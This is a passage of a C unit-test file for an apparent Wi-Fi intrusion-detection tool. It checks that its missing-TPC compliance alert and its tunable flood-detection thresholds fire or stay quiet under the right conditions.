}

static const uint8_t tpc_bss_a[6] = {0x3c,0x37,0x86,0x10,0x00,0x01};
static const uint8_t tpc_bss_b[6] = {0x3c,0x37,0x86,0x10,0x00,0x02};

static void test_tpc_absent_fires_on_designated_5ghz(void) {
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    ASSERT(ownership_add_bssid("3c:37:86:10:00:01"));
    add_reg_ap(&s, "CorpWiFi", tpc_bss_a, 36, CH_SRC_DS_PARAM, "Wi-Fi 5", 120);

    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_TPC_ABSENT_HIGH_BAND);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_WARN);
        ASSERT_STR(s.alerts[i].key, "tpcabsent:3c:37:86:10:00:01");
        ASSERT(strstr(s.alerts[i].detail, "no Power Constraint (32)") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "no TPC Report (35)") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "ch36") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "YOUR network") != NULL);
        /* No ATT&CK technique, deliberately — a compliance gap is not an
         * adversary behaviour. The citation is enforced separately, by
         * tests/test_research_corpus.c. */
        ASSERT_STR(s.alerts[i].technique, "");
    }
    ownership_clear();
}

static void test_tpc_absent_quiet_when_tpc_report_present(void) {
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    ASSERT(ownership_add_bssid("3c:37:86:10:00:01"));
    beacon_ap_t *a = add_reg_ap(&s, "CorpWiFi", tpc_bss_a, 36,
                                CH_SRC_DS_PARAM, "Wi-Fi 5", 120);
    a->reg.tpc_present      = 1;
    a->reg.tpc_tx_power_dbm = 17;

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_TPC_ABSENT_HIGH_BAND), -1);
    ownership_clear();
}

static void test_tpc_absent_quiet_when_power_constraint_present(void) {
    /* Either element on its own is a published ceiling, so either one
     * settles it. Separate case from the TPC Report one because the
     * guard is a disjunction — dropping one half leaves the other
     * passing. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    ASSERT(ownership_add_bssid("3c:37:86:10:00:01"));
    beacon_ap_t *a = add_reg_ap(&s, "CorpWiFi", tpc_bss_a, 36,
                                CH_SRC_DS_PARAM, "Wi-Fi 5", 120);
    a->reg.power_constraint_present = 1;
    a->reg.power_constraint_db      = 3;

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_TPC_ABSENT_HIGH_BAND), -1);
    ownership_clear();
}

static void test_tpc_absent_quiet_on_24ghz(void) {
    /* §11.8 does not apply in the 2.4 GHz plan. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    ASSERT(ownership_add_bssid("3c:37:86:10:00:01"));
    add_reg_ap(&s, "CorpWiFi", tpc_bss_a, 6, CH_SRC_DS_PARAM, "Wi-Fi 5", 120);

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_TPC_ABSENT_HIGH_BAND), -1);
    ownership_clear();
}

static void test_tpc_absent_quiet_on_6ghz(void) {
    /* Channel 37 is a valid number in both 5 and 6 GHz; only
     * channel_source separates them. On 6 GHz the element carrying the
     * power limit is the Transmit Power Envelope (tag 195), which this
     * rule does not read (it is parsed since #101 slice B, reg_6g.h) —
     * so the absence of tags 32/35 there is the wrong element missing,
     * not a finding. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    ASSERT(ownership_add_bssid("3c:37:86:10:00:01"));
    add_reg_ap(&s, "CorpWiFi", tpc_bss_a, 37, CH_SRC_HE_6GHZ, "Wi-Fi 6", 120);

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_TPC_ABSENT_HIGH_BAND), -1);

    /* Control: the same number with a 5 GHz source does fire, which is
     * what makes the line above a statement about the band and not
     * about channel 37. */
    alerts_clear();
    sloth_state_t t; seed_state(&t);
    add_reg_ap(&t, "CorpWiFi", tpc_bss_a, 37, CH_SRC_DS_PARAM, "Wi-Fi 6", 120);
    alerts_update(&t);
    ASSERT(find_alert(&t, ALERT_TYPE_TPC_ABSENT_HIGH_BAND) >= 0);
    ownership_clear();
}

static void test_tpc_absent_quiet_on_legacy_phy(void) {
    /* 802.11a predates 802.11h-2003, so pre-802.11h 5 GHz gear was
     * never required to send either element. The issue asks for this
     * exemption by name. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    ASSERT(ownership_add_bssid("3c:37:86:10:00:01"));
    add_reg_ap(&s, "CorpWiFi", tpc_bss_a, 36, CH_SRC_DS_PARAM, "legacy", 120);

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_TPC_ABSENT_HIGH_BAND), -1);
    ownership_clear();
}

static void test_tpc_absent_quiet_on_someone_elses_ap(void) {
    /* Identical state on a BSSID nobody designated. sloth has no
     * standing to call a third party's posture wrong. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    ASSERT(ownership_add_bssid("3c:37:86:10:00:01"));
    add_reg_ap(&s, "Cafe", tpc_bss_b, 36, CH_SRC_DS_PARAM, "Wi-Fi 5", 120);

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_TPC_ABSENT_HIGH_BAND), -1);
    ownership_clear();
}

static void test_tpc_absent_matches_a_designated_ssid_too(void) {
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    ASSERT(ownership_add_ssid("CorpWiFi"));
    add_reg_ap(&s, "CorpWiFi", tpc_bss_b, 36, CH_SRC_DS_PARAM, "Wi-Fi 5", 120);

    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_TPC_ABSENT_HIGH_BAND) >= 0);
    ownership_clear();
}

static void test_tpc_absent_quiet_without_any_designation(void) {
    /* This case is NOT isolated to the rule's `if (!ownership_any())
     * return;` early-out, and saying so is the honest version. Deleting
     * that line leaves the suite green (measured, not assumed): with
     * nothing designated the per-AP gate below it already matches no
     * AP, so the early return is a cheap skip of the loop and not a
     * guard any observable behaviour depends on. What this case does
     * prove is the outcome — an undesignated run is silent — which is
     * the property the operator cares about and which M5 (deleting the
     * per-AP gate) does turn red. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_reg_ap(&s, "CorpWiFi", tpc_bss_a, 36, CH_SRC_DS_PARAM, "Wi-Fi 5", 120);

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_TPC_ABSENT_HIGH_BAND), -1);
}

static void test_tpc_absent_needs_the_observation_floor(void) {
    /* A BSS caught for one hop has not been listened to long enough for
     * its silence to be the AP's rather than the receiver's. Both sides
     * of the boundary, so a floor of 0 would not pass. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    ASSERT(ownership_add_bssid("3c:37:86:10:00:01"));
    add_reg_ap(&s, "CorpWiFi", tpc_bss_a, 36, CH_SRC_DS_PARAM, "Wi-Fi 5",
               TPC_ABSENT_MIN_OBSERVED_S - 1);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_TPC_ABSENT_HIGH_BAND), -1);

    alerts_clear();
    sloth_state_t t; seed_state(&t);
    add_reg_ap(&t, "CorpWiFi", tpc_bss_a, 36, CH_SRC_DS_PARAM, "Wi-Fi 5",
               TPC_ABSENT_MIN_OBSERVED_S);
    alerts_update(&t);
    ASSERT(find_alert(&t, ALERT_TYPE_TPC_ABSENT_HIGH_BAND) >= 0);
    ownership_clear();
}

static void test_tpc_absent_needs_more_than_one_beacon(void) {
    /* The input review supplied: a --hop run hears ONE beacon from a
       designated 5 GHz AP, hops away and never returns. The entry
       survives long enough to clear the wall-clock floor while its
       regulatory fields were read exactly once, which is "missed it",
       not "absent". */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    ASSERT(ownership_add_bssid("3c:37:86:10:00:01"));
    beacon_ap_t *a = add_reg_ap(&s, "CorpWiFi", tpc_bss_a, 36,
                                CH_SRC_DS_PARAM, "Wi-Fi 5", 120);
    a->frame_count = 1;
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_TPC_ABSENT_HIGH_BAND) < 0);

    /* One short of the floor is still silent, and exactly at it fires —
       so the constant is pinned rather than just "some number". */
    a->frame_count = TPC_ABSENT_MIN_BEACONS - 1;
    alerts_clear();
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_TPC_ABSENT_HIGH_BAND) < 0);

    a->frame_count = TPC_ABSENT_MIN_BEACONS;
    alerts_clear();
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_TPC_ABSENT_HIGH_BAND) >= 0);
}

static void test_tpc_absent_does_not_claim_an_ssid_match_is_yours(void) {
    /* The security-relevant half. The gate accepts a BSSID match OR an
       SSID match, and an SSID is a value an attacker writes into a
       frame — #89 removed it as proof of ownership. An evil twin
       beaconing the operator's ESSID from a stripped hostapd produces
       exactly the no-tag-32/no-tag-35 shape this rule describes, so
       labelling it "YOUR network" was wrong on the case most worth
       getting right. It still fires; it no longer asserts ownership. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    ASSERT(ownership_add_ssid("CorpWiFi"));
    const uint8_t rogue[6] = {0xde,0xad,0xbe,0xef,0x00,0x01};
    add_reg_ap(&s, "CorpWiFi", rogue, 36, CH_SRC_DS_PARAM, "Wi-Fi 5", 120);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_TPC_ABSENT_HIGH_BAND);
    ASSERT(i >= 0);
    if (i < 0) return;
    ASSERT(strstr(s.alerts[i].detail, "YOUR network") == NULL);
    ASSERT(strstr(s.alerts[i].detail, "SSID only")    != NULL);

    /* And a real BSSID match still says so, so the two cases are
       distinguishable rather than both hedged. */
    alerts_clear(); ownership_clear();
    sloth_state_t s2; seed_state(&s2);
    ASSERT(ownership_add_bssid("3c:37:86:10:00:01"));
    add_reg_ap(&s2, "CorpWiFi", tpc_bss_a, 36, CH_SRC_DS_PARAM, "Wi-Fi 5", 120);
    alerts_update(&s2);
    int j = find_alert(&s2, ALERT_TYPE_TPC_ABSENT_HIGH_BAND);
    ASSERT(j >= 0);
    if (j >= 0) ASSERT(strstr(s2.alerts[j].detail, "YOUR network") != NULL);
}

static void test_tpc_absent_quiet_with_no_first_seen(void) {
    /* first_seen 0 is "never recorded", not "seen at the epoch" — a
     * subtraction against it would read as decades of observation. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    ASSERT(ownership_add_bssid("3c:37:86:10:00:01"));
    beacon_ap_t *a = add_reg_ap(&s, "CorpWiFi", tpc_bss_a, 36,
                                CH_SRC_DS_PARAM, "Wi-Fi 5", 120);
    a->first_seen = 0;

    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_TPC_ABSENT_HIGH_BAND), -1);
    ownership_clear();
}

static void test_tpc_absent_is_one_alert_per_bssid(void) {
    /* Two designated APs on one ESS are two devices to reconfigure. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    ASSERT(ownership_add_ssid("CorpWiFi"));
    add_reg_ap(&s, "CorpWiFi", tpc_bss_a, 36, CH_SRC_DS_PARAM, "Wi-Fi 5", 120);
    add_reg_ap(&s, "CorpWiFi", tpc_bss_b, 44, CH_SRC_DS_PARAM, "Wi-Fi 6", 120);

    alerts_update(&s);
    ASSERT_EQ(count_alerts(&s, ALERT_TYPE_TPC_ABSENT_HIGH_BAND), 2);
    ownership_clear();
}

static void test_tpc_absent_detail_names_the_country_when_known(void) {
    /* Whether the AP named a country at all is the operator's next
     * question, so the detail answers it either way. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    ASSERT(ownership_add_bssid("3c:37:86:10:00:01"));
    beacon_ap_t *a = add_reg_ap(&s, "CorpWiFi", tpc_bss_a, 36,
                                CH_SRC_DS_PARAM, "Wi-Fi 5", 120);
    a->reg.country_present = 1;
    snprintf(a->reg.country, sizeof(a->reg.country), "%s", "DE");

    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_TPC_ABSENT_HIGH_BAND);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT(strstr(s.alerts[i].detail, "Country element DE") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "absent too") == NULL);
    }

    alerts_clear();
    sloth_state_t t; seed_state(&t);
    add_reg_ap(&t, "CorpWiFi", tpc_bss_a, 36, CH_SRC_DS_PARAM, "Wi-Fi 5", 120);
    alerts_update(&t);
    int j = find_alert(&t, ALERT_TYPE_TPC_ABSENT_HIGH_BAND);
    ASSERT(j >= 0);
    if (j >= 0)
        ASSERT(strstr(t.alerts[j].detail, "Country element absent too") != NULL);
    ownership_clear();
}

/* ── #120: the remaining thresholds, read through --tune ─────────
 *
 * One test per migrated knob. Each seeds a count (or a spread) that
 * the shipped default does NOT fire on, asserts that, moves the knob
 * past the seeded value, and asserts the rule now fires. The first
 * half is what makes the second mean anything: a rule that fired
 * either way would pass the second assertion with the knob unread.
 *
 * The mutation each was seen to fail under: the use site reading the
 * header #define instead of tune_val() (the knob moves, the rule does
 * not). */

static time_t g_t120_wall;
static time_t t120_wall(void) { return g_t120_wall; }

/* alerts_update() at a chosen evidence-clock second. */
static void t120_update_at(sloth_state_t *s, time_t when) {
    g_t120_wall = when;
    sloth_clock_test_set(NULL, t120_wall);
    alerts_update(s);
    sloth_clock_test_set(NULL, NULL);
}

static void t120_set(const char *spec) {
    char err[160] = "";
    ASSERT_EQ(tune_set(spec, err, sizeof(err)), 0);
}

static void test_beacon_flood_threshold_is_tunable(void) {
    alerts_clear(); beacon_clear(); tune_reset();
    sloth_state_t s; seed_state(&s);
    for (int i = 0; i < 10; i++) {          /* well under the default 40 */
        uint8_t b[6] = { 0x02, 0x00, 0x00, 0x12, 0x00, (uint8_t)i };
        beacon_record(b, "Lab", -40, 6, "OPEN", 100, NULL);
    }
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_BEACON_FLOOD), -1);
    t120_set("beacon.flood_thresh=8");
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_BEACON_FLOOD) >= 0);
    beacon_clear(); tune_reset();
}

static void test_beacon_flood_window_is_tunable(void) {
    alerts_clear(); beacon_clear(); tune_reset();
    sloth_state_t s; seed_state(&s);
    for (int i = 0; i < BEACON_FLOOD_THRESH + 5; i++) {
        uint8_t b[6] = { 0x02, 0x00, 0x00, 0x13,
                         (uint8_t)(i >> 8), (uint8_t)(i & 0xff) };
        beacon_record(b, "Lab", -40, 6, "OPEN", 100, NULL);
    }
    /* beacon_record stamps the real clock; judge the burst 15 s later,
       relative to that, never at an absolute second. */
    time_t later = time(NULL) + 15;
    t120_update_at(&s, later);              /* default window 10 s */
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_BEACON_FLOOD), -1);
    t120_set("beacon.flood_window_s=30");
    t120_update_at(&s, later);
    int idx = find_alert(&s, ALERT_TYPE_BEACON_FLOOD);
    ASSERT(idx >= 0);
    /* The detail reports the window the rule actually used. */
    if (idx >= 0) ASSERT(strstr(s.alerts[idx].detail, "in 30s") != NULL);
    beacon_clear(); tune_reset();
}

static void test_auth_flood_threshold_is_tunable(void) {
    alerts_clear(); auth_clear(); tune_reset();
    sloth_state_t s; seed_state(&s);
    uint8_t ap[6] = { 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x31 };
    time_t now = time(NULL);
    for (int i = 0; i < 10; i++) auth_observe(ap, now);   /* default 30 */
    t120_update_at(&s, now);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_AUTH_FLOOD), -1);
    t120_set("auth.flood_thresh=10");
    t120_update_at(&s, now);
    ASSERT(find_alert(&s, ALERT_TYPE_AUTH_FLOOD) >= 0);
    auth_clear(); tune_reset();
}

static void test_auth_flood_window_is_tunable(void) {
    alerts_clear(); auth_clear(); tune_reset();
    sloth_state_t s; seed_state(&s);
    uint8_t ap[6] = { 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x32 };
    time_t t0 = time(NULL);
    for (int i = 0; i < AUTH_FLOOD_THRESH + 5; i++) auth_observe(ap, t0);
    t120_update_at(&s, t0 + 20);            /* default window 5 s */
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_AUTH_FLOOD), -1);
    t120_set("auth.flood_window_s=30");
    t120_update_at(&s, t0 + 20);
    int idx = find_alert(&s, ALERT_TYPE_AUTH_FLOOD);
    ASSERT(idx >= 0);
    if (idx >= 0) ASSERT(strstr(s.alerts[idx].detail, "in 30s") != NULL);
    auth_clear(); tune_reset();
}

/* assoc_request_observe() stamps sloth_wall(), so the seam pins it. */
static void t120_feed_assoc_at(const uint8_t ap[6], int n, time_t t) {
    g_t120_wall = t;
    sloth_clock_test_set(NULL, t120_wall);
    feed_assoc_reqs(ap, n, 4);
    sloth_clock_test_set(NULL, NULL);
}

static void test_assoc_flood_threshold_is_tunable(void) {
    alerts_clear(); assoc_flood_clear(); assoc_request_clear(); tune_reset();
    sloth_state_t s; seed_state(&s);
    uint8_t ap[6] = { 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x33 };
    time_t t0 = time(NULL);
    t120_feed_assoc_at(ap, 8, t0);          /* default 21 */
    t120_update_at(&s, t0);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ASSOC_FLOOD), -1);
    t120_set("assoc.flood_thresh=8");
    t120_update_at(&s, t0);
    ASSERT(find_alert(&s, ALERT_TYPE_ASSOC_FLOOD) >= 0);
    assoc_flood_clear(); assoc_request_clear(); tune_reset();
}

static void test_assoc_flood_window_is_tunable(void) {
    alerts_clear(); assoc_flood_clear(); assoc_request_clear(); tune_reset();
    sloth_state_t s; seed_state(&s);
    uint8_t ap[6] = { 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x34 };
    time_t t0 = time(NULL);
    t120_feed_assoc_at(ap, ASSOC_FLOOD_THRESH + 5, t0);
    t120_update_at(&s, t0 + 120);           /* default window 60 s */
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ASSOC_FLOOD), -1);
    t120_set("assoc.flood_window_s=300");
    t120_update_at(&s, t0 + 120);
    int idx = find_alert(&s, ALERT_TYPE_ASSOC_FLOOD);
    ASSERT(idx >= 0);
    if (idx >= 0) ASSERT(strstr(s.alerts[idx].detail, "in 300s") != NULL);
    assoc_flood_clear(); assoc_request_clear(); tune_reset();
}

static void test_btm_abuse_threshold_is_tunable(void) {
    alerts_clear(); btm_clear(); ownership_clear(); tune_reset();
    sloth_state_t s; seed_state(&s);
    add_beacon_ap(&s, BTM_AP, "corp-wifi");
    feed_btm_reqs(BTM_AP, BTM_STA, 2, 1, NULL);   /* default 4 */
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_BTM_ABUSE), -1);
    t120_set("btm.abuse_thresh=2");
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_BTM_ABUSE) >= 0);
    btm_clear(); tune_reset();
}

static void test_btm_abuse_window_is_tunable(void) {
    alerts_clear(); btm_clear(); ownership_clear(); tune_reset();
    sloth_state_t s; seed_state(&s);
    add_beacon_ap(&s, BTM_AP, "corp-wifi");
    feed_btm_reqs(BTM_AP, BTM_STA, BTM_ABUSE_THRESH + 1, 1, NULL);
    time_t later = time(NULL) + 120;        /* default window 60 s */
    t120_update_at(&s, later);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_BTM_ABUSE), -1);
    t120_set("btm.abuse_window_s=600");
    t120_update_at(&s, later);
    ASSERT(find_alert(&s, ALERT_TYPE_BTM_ABUSE) >= 0);
    btm_clear(); tune_reset();
}

static void test_sa_query_flood_threshold_is_tunable(void) {
    alerts_clear(); saq_clear(); tune_reset();
    uint8_t bssid[6] = {0xaa,0xbb,0xcc,0x11,0x22,0x35};
    uint8_t sta[6]   = {0x12,0x22,0x33,0x44,0x55,0x35};
    uint8_t f[64];
    time_t now = time(NULL);
    for (int i = 0; i < 4; i++) {           /* default 12 */
        int n = aq_frame(f, ACTION_CAT_SA_QUERY, bssid, sta);
        action_observe(f, n, now);
    }
    sloth_state_t s; seed_state(&s);
    t120_update_at(&s, now);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_SA_QUERY_FLOOD), -1);
    t120_set("saq.flood_thresh=4");
    t120_update_at(&s, now);
    ASSERT(find_alert(&s, ALERT_TYPE_SA_QUERY_FLOOD) >= 0);
    saq_clear(); tune_reset();
}

static void test_sa_query_flood_window_is_tunable(void) {
    alerts_clear(); saq_clear(); tune_reset();
    uint8_t bssid[6] = {0xaa,0xbb,0xcc,0x11,0x22,0x36};
    uint8_t sta[6]   = {0x12,0x22,0x33,0x44,0x55,0x36};
    uint8_t f[64];
    time_t t0 = time(NULL);
    for (int i = 0; i < SAQ_FLOOD_THRESH; i++) {
        int n = aq_frame(f, ACTION_CAT_SA_QUERY, bssid, sta);
        action_observe(f, n, t0);
    }
    sloth_state_t s; seed_state(&s);
    t120_update_at(&s, t0 + 30);            /* default window 10 s */
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_SA_QUERY_FLOOD), -1);
    t120_set("saq.flood_window_s=60");
    t120_update_at(&s, t0 + 30);
    ASSERT(find_alert(&s, ALERT_TYPE_SA_QUERY_FLOOD) >= 0);
    saq_clear(); tune_reset();
}

/* RTS per IEEE 802.11-2020 §9.3.1.2: FC(2) Duration(2) RA(6) TA(6). */
static void t120_feed_rts(const uint8_t ta[6], int n, time_t start, time_t end) {
    static const uint8_t ra[6] = { 0x02, 0xaa, 0xbb, 0xcc, 0xdd, 0x36 };
    uint8_t f[16];
    memset(f, 0, sizeof(f));
    f[0] = (uint8_t)((CTRL_SUB_RTS << 4) | (1 << 2));   /* type 1 */
    f[2] = 0x2c; f[3] = 0x01;                           /* NAV 300 us */
    memcpy(f + 4,  ra, 6);
    memcpy(f + 10, ta, 6);
    for (int i = 0; i < n; i++) {
        time_t t = (n == 1) ? start
                            : start + (time_t)((end - start) * i / (n - 1));
        ctrl_observe(f, (int)sizeof(f), 6, t);
    }
}

static void test_rts_flood_rate_is_tunable(void) {
    alerts_clear(); ctrl_clear(); tune_reset();
    static const uint8_t ta[6] = { 0x02, 0x11, 0x22, 0x33, 0x44, 0x37 };
    t120_feed_rts(ta, 50 * 6, 1000, 1006);  /* 50/s; default 500/s */
    sloth_state_t s; seed_state(&s);
    t120_update_at(&s, 1006);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_RTS_FLOOD), -1);
    t120_set("rts.flood_rate=40");
    t120_update_at(&s, 1006);
    ASSERT(find_alert(&s, ALERT_TYPE_RTS_FLOOD) >= 0);
    ctrl_clear(); tune_reset();
}

static void test_rts_flood_sustain_is_tunable(void) {
    alerts_clear(); ctrl_clear(); tune_reset();
    static const uint8_t ta[6] = { 0x02, 0x11, 0x22, 0x33, 0x44, 0x38 };
    /* Twice the rate, but held 3 s against the 5 s sustain floor. */
    t120_feed_rts(ta, RTS_FLOOD_RATE * 2 * 3, 1000, 1003);
    sloth_state_t s; seed_state(&s);
    t120_update_at(&s, 1003);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_RTS_FLOOD), -1);
    t120_set("rts.flood_sustain_s=2");
    t120_update_at(&s, 1003);
    ASSERT(find_alert(&s, ALERT_TYPE_RTS_FLOOD) >= 0);
    ctrl_clear(); tune_reset();
}

/* The probe window detector runs when a frame is noted, so the knob is
 * moved before the frames are seen, as it is in a real run (--tune is
 * parsed before capture starts). */
static void test_probe_flood_frames_is_tunable(void) {
    alerts_clear(); tune_reset();
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0x39};
    seed_probe_client(&s, mac, 12, 4);      /* default 30 per 5 s */
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_PROBE_FLOOD), -1);
    t120_set("probe.flood_frames=10");
    seed_state(&s);
    seed_probe_client(&s, mac, 12, 4);
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_PROBE_FLOOD) >= 0);
    tune_reset();
}

static void test_probe_flood_window_is_tunable(void) {
    alerts_clear(); tune_reset();
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0x3a};
    /* 40 probes over 20 s: 2/s, so no 5 s window holds 30 of them. */
    seed_probe_client(&s, mac, 40, 20);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_PROBE_FLOOD), -1);
    t120_set("probe.flood_window_s=30");
    seed_state(&s);
    seed_probe_client(&s, mac, 40, 20);
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_PROBE_FLOOD) >= 0);
    tune_reset();
}

static void test_recurring_transit_threshold_is_tunable(void) {
    alerts_clear(); tune_reset();
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0x3b};
    time_t now = time(NULL);
    seed_transit(&s, mac, 2, now);          /* default 3 */
    t120_update_at(&s, now);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_RECURRING_TRANSIT), -1);
    t120_set("transit.recur_thresh=2");
    t120_update_at(&s, now);
    ASSERT(find_alert(&s, ALERT_TYPE_RECURRING_TRANSIT) >= 0);
    tune_reset();
}

static void test_recurring_transit_window_is_tunable(void) {
    alerts_clear(); tune_reset();
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0x3c};
    time_t now = time(NULL);
    /* Three passes 90 min apart: the first is 3 h back, outside the
       2 h default, so only two count. */
    transit_device_t *d = &s.transits[s.transit_count++];
    memset(d, 0, sizeof(*d));
    memcpy(d->mac, mac, 6);
    for (int i = 0; i < 3; i++) d->pass_ts[d->pass_n++] = now - (2 - i) * 5400;
    d->first_seen = d->pass_ts[0];
    d->last_seen  = now;
    d->best_rssi  = -44;
    t120_update_at(&s, now);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_RECURRING_TRANSIT), -1);
    t120_set("transit.window_secs=14400");
    t120_update_at(&s, now);
    ASSERT(find_alert(&s, ALERT_TYPE_RECURRING_TRANSIT) >= 0);
    tune_reset();
}

static void test_queue_evict_report_window_is_tunable(void) {
    alerts_clear(); ownership_clear(); pm_forge_clear(); queue_evict_clear();
    beacon_clear(); tune_reset();
    sloth_state_t s; seed_state(&s);
    static const uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x3d};
    static const uint8_t sta[6]   = {0x02,0xa7,0x00,0x00,0x00,0x3d};
    beacon_record(bssid, "Net", -50, 6, "WPA2", 100, NULL);
    qevict_seed_release(bssid, sta);
    t120_update_at(&s, 1002 + QUEUE_EVICT_REPORT_SECS + 60);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_QUEUE_EVICT), -1);
    t120_set("queue_evict.report_secs=3600");
    t120_update_at(&s, 1002 + QUEUE_EVICT_REPORT_SECS + 60);
    ASSERT(find_alert(&s, ALERT_TYPE_QUEUE_EVICT) >= 0);
    alerts_clear(); queue_evict_clear(); tune_reset();
}

void run_alerts_tests(void) {
    TEST_SUITE("alerts rule firing");
    RUN_TEST(test_port_scan_fires);
    RUN_TEST(test_port_scan_not_flagged_no_fire);
    RUN_TEST(test_deauth_flood_fires);
    RUN_TEST(test_deauth_flood_detail_content);
    RUN_TEST(test_deauth_flood_alert_carries_the_cited_ids);
    RUN_TEST(test_a_rule_with_no_evidence_cites_nothing);
    RUN_TEST(test_a_refired_incident_cites_the_current_ids);
    RUN_TEST(test_an_overlong_citation_count_is_clamped);
    RUN_TEST(test_beacon_flood_fires);
    RUN_TEST(test_beacon_flood_few_no_fire);
    RUN_TEST(test_auth_flood_fires);
    RUN_TEST(test_auth_flood_quiet_no_fire);
    RUN_TEST(test_assoc_flood_fires);
    RUN_TEST(test_assoc_flood_quiet_no_fire);
    RUN_TEST(test_assoc_flood_few_sources_labelled);
    RUN_TEST(test_assoc_flood_my_network_is_crit);
    RUN_TEST(test_btm_abuse_fires_at_threshold);
    RUN_TEST(test_btm_abuse_below_threshold_quiet);
    RUN_TEST(test_btm_abuse_ignores_ordinary_steering);
    RUN_TEST(test_btm_abuse_evil_twin_candidate_is_crit);
    RUN_TEST(test_btm_abuse_real_half_candidate_is_not_twin);
    RUN_TEST(test_btm_abuse_unattributed_pair_matches_either_half);
    RUN_TEST(test_btm_abuse_source_never_beaconed_reported);
    RUN_TEST(test_btm_abuse_known_source_omits_the_tell);
    RUN_TEST(test_btm_abuse_fabricated_candidate_reported);
    RUN_TEST(test_btm_abuse_my_bssid_is_crit);
    RUN_TEST(test_btm_abuse_rostered_client_is_crit);
    RUN_TEST(test_btm_abuse_dedup_key_is_the_pair);
    RUN_TEST(test_btm_abuse_reports_total_alongside_imminent);
    RUN_TEST(test_downgrade_flags_transition_mode);
    RUN_TEST(test_downgrade_flags_pure_wpa3_is_clean);
    RUN_TEST(test_downgrade_flags_mfp_optional_needs_sae);
    RUN_TEST(test_downgrade_flags_mfp_off_is_not_this_finding);
    RUN_TEST(test_downgrade_flags_wpa1_needs_rsn);
    RUN_TEST(test_downgrade_flags_family_not_substring);
    RUN_TEST(test_wpa_downgrade_transition_fires);
    RUN_TEST(test_wpa_downgrade_observation_floor);
    RUN_TEST(test_wpa_downgrade_two_kinds_two_alerts);
    RUN_TEST(test_wpa_downgrade_owe_transition_needs_the_pair);
    RUN_TEST(test_wpa_downgrade_my_bssid_is_crit);
    RUN_TEST(test_wpa_downgrade_exercised_lane_is_crit);
    RUN_TEST(test_wpa_downgrade_stale_delta_does_not_escalate);
